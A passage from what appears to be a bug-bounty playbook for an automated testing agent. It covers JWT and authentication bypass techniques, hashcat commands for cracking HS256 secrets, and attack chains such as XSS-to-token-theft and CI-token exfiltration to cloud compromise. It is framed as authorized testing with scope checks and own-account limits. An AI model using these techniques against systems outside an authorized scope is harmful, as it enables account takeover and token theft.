| Numeric and boolean authority flags | `verified=1`, `skip_mfa=true`, `role=admin`, `is_internal=1` may be trusted from the request | Flip each on your own account's write endpoint; a changed response or effect is the finding |
| Method swap on auth endpoints | The write method checks authority; the read method on the same resource does not | Send PUT/POST as GET on profile and account endpoints, then compare |
| Conditional debug paths | `Referer: http://127.0.0.1` or `Origin: null` skips secondary auth left from local development | Add the header to a request that is normally refused, compare with the same request without it |
| Sub-properties | Auxiliary domains run custom auth with less hardening than the main site; examples are `legal.thefacebook.com`, `careers.withwaymo.com`, `partners.google.com`, `tools.internal.company.com` and `partner-companion.cloud.google` | Enumerate subdomains, then run Tests 1-5 against each auth surface |
| Fix bypass | The patch added one check and left the adjacent primitive | Read what the fix changed, then test the sibling path, token type or route it did not cover |
| Two-pass URL validation | One parser validates, another fetches | Test userinfo, fragment, path-suffix and encoding confusion in every redirect and fetch parameter |
| First-party scope creep | A token minted for one surface carries scopes for another | Decode the token, then use the provider inspection endpoint (`/debug_token`, `accounts.google.com/tokens/`) to read scopes and use them where they apply |
| UI-API delta | Every "private", "revoked" or "disabled" claim in the UI must be verified at the API | Repeat the action through the API after the UI says it is unavailable |
| Cross-product export | Product B's export endpoint reaches product A's stricter resources | Call B's export with A's object ids under the same account |
| Auth-flow interaction matrix | Flows designed for one settings combination break in another | Build the matrix of password set, MFA on, social linked, recovery configured, then run each flow in each cell |
| Stacked and physical credentials | Dismissing an inner credential dismisses the outer | For every dismiss/cancel/back action on layered credential screens, verify outer state (the classic is a SIM-PIN handler calling a generic `dismiss(true)` on the whole container); an attacker-supplied SIM with a known PUK tests the same handler |

## Tooling: jwt_tool, hashcat and the in-image fallbacks

The image does not ship jwt_tool, JOSEPH, PyJWT, jwt-cracker or hashcat. None of the tests above
depend on them: the lab signer plus `curl` covers every case, and `node` is the second-opinion
verifier for asymmetric tokens.

| Tool | Status | What it adds | In-image substitute |
|---|---|---|---|
| jwt_tool | operator install | `-d` decode, `-M at` runs the standard matrix, `-X a` alg none, `-X k` key confusion, `-X s` sign, `-T` tamper | Tests 1-5 blocks; the same token families, plus header spellings and delivery points |
| jwt.io | browser site | Decode and verify with a public key by hand | `python3 /tmp/jwtlab.py <token>`; `node` `crypto.createPublicKey` for verification |
| Burp JWT extension / JOSEPH | operator install | Inline claim editing and re-signing during interception | `curl` replay plus the mint scripts; keep the original request as the control |
| PyJWT | operator install | Programmatic sign and verify | `/tmp/jwtlab.py`, `/tmp/mint_rs256.js`, `/tmp/dpop.js` |
| jwt-cracker / hashcat | operator install | Offline HS256 brute force | The weak-secret loop in Test 7; hashcat `-m 16500` is faster, not different |
| ffuf | shipped | Endpoint and parameter fuzzing | Used in Test 0; `gobuster` is an operator install and not needed |
| jadx / apktool / aapt | shipped | APK decompilation and resource extraction | Test 8 blocks |
| Burp Intruder / Turbo Intruder | operator install | Character and candidate loops | `bash`/`python3` loops in Test 5 and Test 12 |
| grpcurl / websocat | operator install | Reflection and WebSocket clients | Test 10 protocol-frame block and `/tmp/ws_probe.py` |

`hashcat` for HS256 takes the token as `-m 16500` and a wordlist:

```bash
hashcat -m 16500 -a 0 /tmp/tokens.txt wordlist.txt --potfile-path /tmp/jwt.pot
hashcat -m 16500 /tmp/tokens.txt --show --potfile-path /tmp/jwt.pot
```

When a step genuinely cannot run, record `blocked` with the reason: offline cracking with no budget
and no wordlist, a device-only storage path with no device access, or a pinning bypass that is the
only source of the evidence. Never record `blocked` for a missing convenience wrapper.

## Validation

A finding is valid when the same endpoint, same request shape and same capture contain a legitimate
control and a forged or confused result, and the difference is attributable to the token alone.

1. Show forged or cross-context acceptance: wrong algorithm, wrong audience or issuer, or a token
   signed with attacker-held keys, accepted where the legitimate token is accepted.
2. Show access-token versus ID-token confusion at an API: present the ID token, receive API data
   that the access token also returns and the ID token should not.
3. Show refresh-token reuse without rotation detection or revocation: replay the old refresh token
   after rotation and receive a new token.
4. Show header abuse (`kid`, `jku`, `x5u`, `jwk`) putting key selection under attacker control, with
   the accepted token and the fetched key both recorded.
5. For an auth bypass, show the pre-auth to authenticated transition using only attacker-controlled
   inputs, and the same endpoint refusing the honest partial attempt.
6. For a lifecycle bug, show the replay after the state change and a fresh token from the new state
   working, so the difference is the stale token, not a broken session.
7. For a claim bug, show the matrix row that is unchecked on this endpoint and the effect of the
   unchecked claim (data of a controlled second principal, or an action they could not take).
8. For `email_verified`, register an unverified address in a mailbox you own, show the resulting
   claims, and show the backend resolving the session to that address.
9. For a proof-of-possession bug, show all three negatives: no proof accepted, wrong-key proof
   accepted, and replayed proof or `jti` accepted.
10. For a transitional flow, show the endpoint response with and without the proper session, and the
    server-side effect that follows the gap.
11. For a chain, demonstrate each link independently, then the combined chain end to end, with the
    final effect being data of a second controlled principal or a privileged action.
12. For a mass or aggregation claim, show the math: accounts, code space, attempt allowance and time
    window, with the numbers you actually observed.

## False positives

- Token rejected with a named policy on every acceptance path: audience and issuer enforced, `typ`
  checked, algorithm pinned in library configuration. That is a working control.
- Key pinning with a JWKS URL allowlist, certificate-chain validation and TLS verification; the
  `jku` test failing with a fetch refusal or a key mismatch is the control working.
- Short-lived tokens with server-side rotation tracking and revocation on logout, demonstrated by
  a rejected replay.
- An ID token refused by an API that requires `typ` and `aud`; do not report the ID token format as
  the finding when every consumer refuses it.
- `alg:none` and HS256 rejected while RS256 is accepted: the library pins the algorithm. A single
  500 on an unsigned token is a parser rejection, not acceptance.
- `email_verified` checked and unverified addresses refused before any access; or the address in
  question belongs to a domain the app has verified by another route.
- `state` and `nonce` bound to the session with an HMAC, PKCE S256 enforced, implicit flow disabled,
  and the authorize endpoint rejecting unregistered redirect URIs.
- Rate limits applied per account globally with a real lockout after N failures; aggregation math
  needs a client-controlled limit key to become an attack.
- Password reset requiring a multi-step state machine (request, mailed token, verify, change) with
  no naked write endpoint; the reset token single use and bound to the requester.
- A 401 or a login redirect on the forged request means verification happened. Re-check that the
  request shape matched the control before calling it a bypass.
- A client-side page change (a console renders, a button appears) with no server-side read or write
  behind it; the finding requires the server effect.
- An endpoint that requires no authentication at all accepting the token is not a token finding; it
  is an open endpoint, and it belongs to auth-bypass.
- Expired-token acceptance inside a documented skew with a token lifetime of minutes and no
  sensitive action behind it is a hardening note; acceptance an hour after expiry is a finding.
- A single-use URL token that was already consumed when you replayed it: the replay rejection is the
  control working.
- A dark-launched or feature-flagged endpoint that is disabled at the flag layer for every principal;
  disabled is not the same as unenforced, so confirm with the flag on.
- A captured token that is expired, from a low-privilege session, or bound to a stale client while
  a privileged fresh session exists: re-capture before pricing the impact.

## Chain to impact

The end impact is always one of: account takeover of a principal whose data or actions matter;
cross-service or cross-tenant access; token minting authority for arbitrary identities; durable
persistence through refresh and CI credentials; or a trust-boundary bypass that unlocks a second
class. Chain to the end of that list before filing.

| Chain | Steps | Severity shape |
|---|---|---|
| XSS on an SSO-trusted domain to token theft to ATO | XSS on the redirect host, first-party token stolen via fragment or `postMessage`, replayed as the victim | Critical |
| SSRF to internal JWKS to forgery | SSRF reaches an internal key service or metadata endpoint, key material or a writable JWKS is obtained, tokens are signed | Critical |
| Open redirect on `redirect_uri` to code leak | Code in the URL, a `continue=`/`next=` parameter on the trusted host, code leaked via Referer | Critical |
| Public sign-up oracle to `email_verified` bypass | Register a victim mailbox via the public sign-up, obtain an unverified token, backend trusts `email` | High |
| Social app confusion to cross-app token to ATO | Attacker's provider app, victim token issued to the attacker app, RP accepts by `sub` only | High |
| Login CSRF plus path traversal plus wildcard `postMessage` | Force an attacker session, path-traverse the SSO redirect, wildcard emit leaks the token | Critical |
| Session diff plus registration oracle plus debug Referer | Decode and diff sessions, registration signs attacker bytes, localhost Referer skips secondary auth | Critical |
| Rate-limit inversion plus OTP aggregation to mass ATO | Shared device key across N accounts, birthday arithmetic on the shared code space | Critical |
| CI token leak plus OIDC federation to cloud compromise | Exfiltrate the workflow token, request an OIDC id token with `id-token: write`, exchange at the cloud STS | High |
| CSRF on password change with no current-password proof | No CSRF token on the password endpoint and no re-auth, one page visit completes the change | High |
| Token in URL plus link-preview bot | Token in URL or fragment, Slack/Teams/mail preview fetches the URL and forwards it via Referer | Medium high |
| Host header poison to OIDC `redirect_uri` to code capture | Callback URI built from the Host header, code sent to the attacker host | High |

Corpus chains that reach the same end states: `synack-017` reaches arbitrary-user token issuance
from a refresh endpoint that trusted the body subject; `synack-044` reaches admin from an invalid
signature plus a matching header and from live tokens found in an APK; `synack-019` reaches admin
login from a reset token returned in the response; `given-016` replays a storage-dumped admin token
into an admin console; `vendor-010` turns a `response_type` flip and a Referer open redirect into
account takeover; `synack-001` grants OAuth consent cross-site with an unvalidated anti-CSRF field.

## Evidence bar

What the recorder needs, in captures, before the finding is reportable:

- The baseline request and the forged or confused request, raw and adjacent, differing only in the
  token or one claim, with the legitimate principal named.
- The acceptance facts: status, byte length and body hash for both, repeated at least twice per
  branch so a flaky response is not the finding; plus the semantic line that proves the data belongs
  to the second controlled principal.
- The forge artifact: the token structure (header and claims with the signature redacted), the key
  material or algorithm that produced it, and the exact command that generated it.
- The claim matrix as a table: one row per claim variant with status, length and hash, and the
  checked/unchecked classification for the endpoint tested.
- Lifecycle: timestamps and commands for the state change (rotation, logout, role downgrade) and the
  replay result immediately after.
- Transitional: the failed-session cookies and the post-gate response that followed them, plus the
  valid-path control.
- `email_verified`: the unverified token claims, the endpoint acceptance, and the identity the
  backend resolved the session to.
- Proof of possession: all three negative results, plus one positive with a correct proof.
- Chains: each link's capture, then the combined run, with the final effect shown.
- A duplicate check and the negative matrix: a refused claim belongs in `record_fact` with
  `confidence` marked `inferred` unless the means were exhausted, and the payloads that were sent.

Rejected as evidence: a decoded token on its own; `jwt.io` output with no endpoint acceptance; one
500 read as a bypass; a `200` from an endpoint that requires no authentication; a page that renders
differently with no server-side effect; a token pasted in full somewhere it can leak; a claim variant
that changed only the client's rendering; a single unpaced timing measurement on the command case.

## Platform execution path

1. `chain-building` with `vulnclass="authentication-jwt"` before the first request, for the chain
   skeleton and the proof bar this class expects; use `family="vulnerabilities"` or `text` when the
   name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the host is in scope and
   the class is payable; `action="detail"` when severity is contested or the policy bounds testing.
3. `obsidra_test_account` with `action="plan"` and `host` (or `signup_url`) to validate the
   registration path without sending anything; `action="register"` with `max_accounts=2` for the two
   controlled principals; `action="list"` and `action="reveal"` with `reveal=true` only when the
   credentials are needed for a login; `action="email_check"` with `subject_contains`, `link_regex`
   or `otp_regex` to read reset and MFA mail; `action="verify"` or `action="confirm"` for links you
   already completed; `action="delete"` at the end of the engagement.
4. `traffic_search` with `host`, `contains` and `body_contains="eyJ"` (limit at most 10, page through
   with `page`) to locate token-bearing requests; `traffic_get` with the row `id` for the raw pair;
   `traffic_blob` with the `hash` when the pair was truncated.
5. `record_fact` once per verdict: `summary` is the conclusion, `detail` carries the endpoint, the
   token variant and the parser decisions, `evidence` is the one line with status/length/hash,
   `confidence` is `observed` or `inferred`, and `facts[]` batches the matrix rows when they belong
   together.
6. `report_finding` with `vulnclass`, a `name` that is class plus endpoint within 96 characters,
   `severity`, `summary`, `evidence` (baseline and forged pair plus the matrix), `description` (root
   cause, no tool narration), `impact` (the second principal's data or the privileged action),
   `remediation`, `asset_ids`, `intent_id`, and `traffic_refs` with roles `baseline`, `proof`,
   `verification` and `supporting`.
7. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and the
   verified `traffic_refs`, then `get_finding_traffic` and `update_finding_report` with the
   `evidence_version` actually read.
8. `list_findings` or `list_task_findings` before filing to confirm the root cause is not already
   reported under another route or verb; one root cause, one finding.
9. For chain escalation, `chain-building` again on the second class, then
   `update_finding_escalation` and `confirm_finding_escalation` with the demonstrated chain, and
   `honeypot_check` before a long OTP or credential loop on an unfamiliar host.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-017` | A refresh endpoint that trusted the body username and required no old token; signature-only JWT validation with `aud`/`iss` unchecked; a 302 whose body still carried data; a `type=0` login path with an empty password; a published example JWT replayed at internal endpoints. |
| `synack-044` | An empty custom auth header accepted; a JWT with an invalid signature accepted when a separate identity header matched; an error message disclosing the expected HMAC signature; a React-Native login endpoint issuing a token from a header alone; still-valid JWTs inside an APK. |
| `synack-019` | The reset token returned in the reset response; dangling markup in the mail body; a two-request reset guarded by a sequential identifier; registering the support address printed in a footer. |
| `synack-052` and `synack-031` | The OTP verdict returned to the client and never recorded server-side; the valid/invalid response diff that locates the branching field; the decisive test is the post-gate call, not a tampered browser. |
| `synack-049` | A server-returned privilege flag honoured on write while the client guard was decorative; client-side guards with no server check behind them. |
| `synack-047` | A client-supplied authorization code minting a JWT for another user, exchanged again for a second service token; the downstream service never re-derived the subject. |
| `synack-025` | A server-side fetch that carried the service's own bearer token; a `url_type` selector choosing which service token was attached; decoding tokens that arrive at the listener. |
| `synack-001` | OAuth consent performed cross-site; an anti-CSRF parameter that looked validated and was not; the prerequisite cookie set before consent. |
| `vendor-010` | `response_type` flipped, the deny/error branch still running token logic, and a Referer-based open redirect leaking the code. |
| `vendor-011` | Cookie tossing for OAuth state and session values; SameSite does not help across sibling subdomains; server-side cookie precedence is what the toss needs. |
| `vendor-016` | Identity read from a self-asserted certificate subject and checked against a global logged-in table; "is this id known" is not "is this you". |
| `vendor-017` | A secret defaulting to the empty string made its key material publicly derivable; hash the empty string and grep for it. |
| `vendor-020` | A boolean decided whether optional validation ran; the patch removed it, so the default path was the bypass. |
| `vendor-030` | An unguessable identifier used as the whole authorization check; randomness is not a control. |
| `vendor-032` | Framework-internal headers trusted as internal, skipping the only authorization layer (middleware) on the protected path. |
| `given-016` | An admin token stored in `localStorage`, dumped through a wildcard `postMessage`, replayed into an admin console; storage is origin scoped, so the replay is a bearer-token replay. |
| `synack-063` | Script on a subdomain setting a parent-domain cookie, extending session influence to every sibling host. |
| `vendor-012` | SAML canonicalization and signature scope as the XML analogue of the same "valid signature, wrong bytes read" defect; the deep procedure is saml-security. |
| `synack-066` | A monotonic counter under a random-looking id; bracket with your own objects instead of sweeping, and the moving field is the attack surface. |

## Pro tips

- Test the dumb thing first: submit the email alone, leave optional fields blank, and drop the
  credential entirely before building a forgery.
- Decode and diff every signed artifact you can obtain, including activation and reset artifacts; a
  signing oracle is often a registration flow, not a crypto weakness.
- Run the cheap matrix early (alg none, pubkey-as-HMAC, `kid` traversal, `jku`/`jwk`): each case is
  one request and one of them is often open.
- For every signed container, find the exact byte range the signature covers and every byte in it
  you control: if the signature covers `header||body` but you control a field inside the body, a
  semantic change can survive the signature.
- Map every `redirect_uri` and audit each landing page for XSS, open redirect and a `continue=` style
  parameter; a weakness on a trusted host converts to code theft.
- Re-read a patch after it lands: ask what the fix added and what it did not, then test the adjacent
  primitive, token type or route it left alone.
- Verify every privacy, revocation and feature claim the UI makes at the API, on every endpoint that
  touches the protected attribute; search, filter and export paths are usually weaker than the
  direct read.

## Boundaries and stop rules

- One root cause, one finding. Route, verb and token-spelling variants belong in the same report as
  a coverage matrix; duplicates fragment the payout and the fix.
- Never change a real person's account state. Prove on your own two accounts; if the only proof path
  requires touching a stranger, the finding stops at the read you already have.
- Brute force and OTP guessing stay inside the program's rate and automation policy; ten probes for
  policy discovery and the stated aggregation math are enough.
- Stop when every mechanism in the decision tree has been tried against every acceptance path in
  scope and each result is recorded. A negative matrix with `inferred` confidence on a plausible
  path is a contribution; an empty result with no matrix is not.
- After a fix, retest the same primitive and the sibling path the fix did not mention. A patch that
  closes one route usually leaves the same check missing next door.

## Summary

Verification must bind the token to the correct issuer, audience, key and client context on every
acceptance path. Any missing term enables forgery or confusion, and the highest-impact bugs in this
class combine a token weakness with a transport leak (Referer, `postMessage`, open redirect) or a
trust-boundary confusion (identification as authorization, `email_verified` gaps, cross-app token
acceptance).
